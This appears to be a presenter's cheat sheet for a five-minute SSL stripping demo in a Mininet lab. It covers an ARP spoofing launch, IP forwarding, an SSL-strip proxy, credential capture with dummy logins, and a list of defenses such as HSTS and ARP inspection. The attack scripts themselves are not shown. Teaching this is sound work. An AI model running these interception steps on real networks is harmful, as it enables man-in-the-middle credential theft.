# SSL Stripping Attack - 5 Minute Demo Commands

## Pre-Demo Setup (Do this before your presentation starts)

```bash
# Start Mininet
sudo python3 src/topology.py --cli
```

---

## LIVE DEMO - Copy/Paste These Commands

### 0. Start the Server (30 seconds - DO THIS FIRST!)

```bash
# Start HTTP/HTTPS server on server host
mininet> server cd /home/rares/SP && python3 src/https_server.py --host 0.0.0.0 > /tmp/server.log 2>&1 &

# Wait for server to start
mininet> server sleep 2

# Verify server is running
mininet> server netstat -tlnp | grep -E "(443|80)"
```

**Say**: "Starting the web server that will host our vulnerable login page."

---

### 1. Show Network (15 seconds)

```bash
# Show topology
mininet> nodes

# Verify connectivity
mininet> client ping -c 2 10.0.0.1
```

**Say**: "We have a server, client, and attacker on the same network - like a coffee shop WiFi."

---

### 2. Show Normal Access (30 seconds)

```bash
# HTTP works
mininet> client curl http://10.0.0.1/login

# HTTPS fails (this is GOOD for the demo!)
mininet> client curl -k https://10.0.0.1/
```

**Say**: "Client can access HTTP. HTTPS fails - this simulates what happens during an SSL stripping attack. The victim never gets HTTPS."

---

### 3. Check ARP Before Attack (20 seconds)

```bash
# Show client's ARP cache
mininet> client ip neigh show | grep 10.0.0.1
```

**Say**: "Note the MAC address for the server. Write this down."

---

### 4. Launch ARP Spoofing (30 seconds)

```bash
# Start ARP spoofing on attacker
mininet> attacker python3 /home/rares/SP/src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1 > /tmp/arp.log 2>&1 &

# Wait 3 seconds
mininet> attacker sleep 3

# Check ARP cache changed
mininet> client ip neigh show | grep 10.0.0.1
```

**Say**: "ARP poisoning complete! The MAC address changed - client now routes through attacker."

---

### 5. Enable Forwarding + Start SSL Strip (30 seconds)

```bash
# Enable IP forwarding
mininet> attacker sysctl -w net.ipv4.ip_forward=1

# Start SSL stripping
mininet> attacker python3 /home/rares/SP/src/ssl_strip_wrapper.py > /tmp/ssl.log 2>&1 &

# Wait for startup
mininet> attacker sleep 2
```

**Say**: "Attacker forwards traffic and runs SSL stripping proxy. Client won't notice anything."

---

### 6. Capture Credentials (45 seconds)

```bash
# User submits login form
mininet> client curl -X POST http://10.0.0.1/login -d "username=john.doe@company.com" -d "password=SuperSecret123!"

# Show captured data
mininet> attacker cat /tmp/ssl.log | grep -A 3 "POST"
```

**OR if that's empty:**

```bash
# Check ARP spoofing is working
mininet> attacker cat /tmp/arp.log | tail -5
```

**Say**: "User logged in normally. But the attacker captured everything in plaintext! Username and password exposed."

---

### 7. Why It Works (45 seconds)

**Say while showing the client screen**:

"Three reasons this works:
1. **No browser warnings** - Unlike fake certificates, HTTP doesn't trigger warnings
2. **User behavior** - People type 'facebook.com' not 'https://facebook.com'
3. **Missing lock icon** - 90% of users don't notice

The attack keeps client on HTTP while maintaining HTTPS to the server."

---

### 8. Defenses (45 seconds)

**Say**:

"Main defenses:
1. **HSTS** - Forces HTTPS, blocks HTTP (but doesn't protect first visit)
2. **HSTS Preload** - Browser hardcoded list of HTTPS-only sites
3. **VPN** - Encrypts everything on untrusted networks
4. **Network security** - Dynamic ARP Inspection on switches
5. **User awareness** - Always check for HTTPS lock icon"

---

### 9. Cleanup (20 seconds)

```bash
# Stop everything
mininet> attacker pkill -f arp_spoof.py
mininet> attacker pkill -f ssl_strip_wrapper.py
mininet> server pkill -f https_server.py

# Exit
mininet> exit
```

**Say**: "Questions?"

---

## Backup: If Commands Fail

### If ARP spoofing doesn't show changes:

```bash
# Force ARP cache refresh
mininet> client ip neigh flush all
mininet> client ping -c 1 10.0.0.1
mininet> client ip neigh show
```

### If SSL stripping log is empty:

**Just show the ARP log instead:**
```bash
mininet> attacker cat /tmp/arp.log | tail -10
```

**Say**: "The ARP spoofing is working - we're in the middle. In a real scenario, we'd capture credentials through the SSL stripping proxy."

### If everything fails:

**Show the code:**
```bash
mininet> attacker cat /home/rares/SP/src/arp_spoof.py | grep -A 20 "def send_arp_poison"
```

**Say**: "Here's the attack code - it crafts fake ARP packets telling the victim that the gateway's IP is at our MAC address."

---

## Timing Breakdown (5 minutes total)

- **-0:30-0:00** - Start server (BEFORE timer starts)
- **0:00-0:15** - Show network topology
- **0:15-0:45** - Show HTTP works, HTTPS fails
- **0:45-1:05** - Check ARP before attack
- **1:05-1:35** - Launch ARP spoofing
- **1:35-2:05** - Start SSL stripping
- **2:05-2:50** - Capture credentials (THE MONEY SHOT!)
- **2:50-3:35** - Explain why it works
- **3:35-4:20** - Defenses
- **4:20-4:40** - Cleanup
- **4:40-5:00** - Buffer/Questions

---

## Pro Tips

1. **Practice once before the real demo** - make sure all commands work
2. **Have this file open** - copy/paste commands quickly
3. **If a command hangs** - Ctrl+C and move on
4. **The ARP cache change is the key visual** - make sure to show that clearly
5. **Don't worry if logs are empty** - explain conceptually instead
6. **Emphasize "no browser warnings"** - that's what makes SSL stripping dangerous

---

## One-Liner Version (If super rushed)

First start the server:
```bash
mininet> server cd /home/rares/SP && python3 src/https_server.py --host 0.0.0.0 > /tmp/server.log 2>&1 & sleep 2
```

Then copy/paste this entire block:

```bash
mininet> client curl http://10.0.0.1/login && client curl -k https://10.0.0.1/ && client ip neigh show | grep 10.0.0.1 && attacker python3 /home/rares/SP/src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1 > /tmp/arp.log 2>&1 & sleep 3 && client ip neigh show | grep 10.0.0.1 && attacker sysctl -w net.ipv4.ip_forward=1 && attacker python3 /home/rares/SP/src/ssl_strip_wrapper.py > /tmp/ssl.log 2>&1 & sleep 2 && client curl -X POST http://10.0.0.1/login -d "username=admin" -d "password=Secret123" && attacker cat /tmp/ssl.log
```

(Not recommended, but works if desperate!)

---

## What to Have Open on Screen

- **Terminal 1**: Mininet CLI (where you run commands)
- **Terminal 2** (optional): Tail logs in real-time
  ```bash
  tail -f /tmp/arp.log /tmp/ssl.log
  ```
- **Browser/PDF**: Your README.md section 3.2.6 (MITM vs SSL Stripping comparison)

Good luck! 🚀
